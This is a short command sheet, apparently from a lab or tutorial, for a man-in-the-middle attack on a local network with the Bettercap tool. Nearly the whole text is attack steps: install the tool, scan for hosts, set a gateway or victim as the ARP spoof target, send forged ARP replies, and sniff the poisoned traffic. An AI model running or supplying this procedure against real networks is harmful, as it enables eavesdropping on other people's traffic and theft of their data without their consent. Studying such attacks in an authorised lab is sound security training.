# Commands — MITM Attack with Bettercap

Replace `eth0` with your attacker machine's actual interface (check with
`ip a`), and `<victim_ip>` / `192.168.160.1` with your actual target IP.

## 1) Install Bettercap

```bash
sudo apt-get update
sudo apt-get install bettercap
```

## 2) Launch Bettercap

```bash
sudo bettercap -iface eth0
```

## 3) Discover Hosts on the Network

```
net.show
```
`net.show` displays all devices Bettercap has discovered on the local
network via ARP scanning (IP, MAC, vendor, name, sent/recv bytes, last
seen).

## 4) Set the ARP Spoof Target(s)

```
set arp.spoof.targets 192.168.160.1
```
Set this to the gateway/router IP (or a specific victim IP) you want to
poison.

## 5) Start ARP Spoofing

```
arp.spoof on
```
Begins sending forged ARP replies so the target associates the attacker's
MAC address with the spoofed IP, positioning the attacker as
man-in-the-middle for that traffic.

## 6) Start Traffic Sniffing

```
net.sniff on
```
Captures and analyzes network traffic passing through the attacker's
interface — including DNS/mDNS queries and other visible protocol data
from the poisoned link.

## 7) Stop the Attack

```
arp.spoof off
net.sniff off
q
```
